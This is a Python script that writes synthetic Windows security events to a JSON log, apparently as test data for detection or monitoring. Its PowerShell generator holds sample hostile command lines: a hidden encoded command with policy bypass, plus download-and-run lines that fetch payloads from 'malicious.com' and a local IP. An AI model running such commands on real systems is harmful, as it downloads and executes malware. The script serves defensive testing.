import json
import time
import random
from datetime import datetime, timedelta
import os
from faker import Faker

fake = Faker()

LOG_DIR = os.path.join(os.path.dirname(__file__), "..", "logs")
os.makedirs(LOG_DIR, exist_ok=True)
SECURITY_LOG_FILE = os.path.join(LOG_DIR, "security_events.json")

def generate_failed_login():
    return {
        "EventID": 4625,
        "Timestamp": datetime.now().isoformat(),
        "User": fake.user_name(),
        "SourceIP": fake.ipv4_public(),
        "Status": "Failed",
        "LogonType": random.choice([2, 3, 10]),
        "Description": "An account failed to log on."
    }

def generate_brute_force():
    user = fake.user_name()
    ip = fake.ipv4_public()
    events = []
    base_time = datetime.now() - timedelta(minutes=random.randint(1, 5))
    for i in range(random.randint(5, 15)):
        event_time = base_time + timedelta(seconds=i*5)
        events.append({
            "EventID": 4625,
            "Timestamp": event_time.isoformat(),
            "User": user,
            "SourceIP": ip,
            "Status": "Failed",
            "LogonType": 3,
            "Description": "An account failed to log on."
        })
    return events

def generate_suspicious_powershell():
    payloads = [
        "powershell.exe -ExecutionPolicy Bypass -WindowStyle Hidden -EncodedCommand JABzAD0ATgBlAHcALQBPAGIAagBlAGMAdAAgAEkATwAuAE0AZQBtAG8AcgB5AFMAdAByAGUAYQBtACgAWwBDAG8AbgB2AGUAcgB0AF0AOgA6AEYAcgBvAG0AQgBhAHMAZQA2ADQAUwB0AHIAaQBuAGcAKAAiAEgA...",
        "powershell.exe IEX (New-Object Net.WebClient).DownloadString('http://malicious.com/payload.ps1')",
        "powershell -w hidden -nop -ep bypass -c \"& { $path = $env:temp + '\\malware.exe'; (New-Object Net.WebClient).DownloadFile('http://192.168.1.100/malware.exe', $path); Start-Process $path }\""
    ]
    return {
        "EventID": 4688,
        "Timestamp": datetime.now().isoformat(),
        "User": fake.user_name(),
        "ProcessName": "powershell.exe",
        "CommandLine": random.choice(payloads),
        "Description": "A new process has been created."
    }

def generate_malware_detection():
    malware_names = ["Trojan:Win32/Emotet", "Ransom:Win32/WannaCrypt", "Backdoor:PHP/WebShell"]
    return {
        "EventID": 1116,
        "Timestamp": datetime.now().isoformat(),
        "User": fake.user_name(),
        "FileName": fake.file_name(extension="exe"),
        "ThreatName": random.choice(malware_names),
        "Action": "Quarantined",
        "Description": "The antimalware platform detected malware or other potentially unwanted software."
    }

def main():
    print(f"Starting log generation. Logs will be written to {SECURITY_LOG_FILE}")
    print("Press Ctrl+C to stop.")
    try:
        while True:
            event_type = random.choices(
                ["failed_login", "brute_force", "powershell", "malware", "normal"], 
                weights=[10, 5, 2, 1, 80], 
                k=1
            )[0]
            
            events_to_write = []
            
            if event_type == "failed_login":
                events_to_write.append(generate_failed_login())
            elif event_type == "brute_force":
                events_to_write.extend(generate_brute_force())
            elif event_type == "powershell":
                events_to_write.append(generate_suspicious_powershell())
            elif event_type == "malware":
                events_to_write.append(generate_malware_detection())
            else:
                events_to_write.append({
                    "EventID": 4624,
                    "Timestamp": datetime.now().isoformat(),
                    "User": fake.user_name(),
                    "SourceIP": fake.ipv4_private(),
                    "Status": "Success",
                    "Description": "An account was successfully logged on."
                })
            
            with open(SECURITY_LOG_FILE, "a") as f:
                for event in events_to_write:
                    f.write(json.dumps(event) + "\n")
                    
            time.sleep(random.uniform(0.5, 2.0))
    except KeyboardInterrupt:
        print("\nLog generation stopped.")

if __name__ == "__main__":
    main()
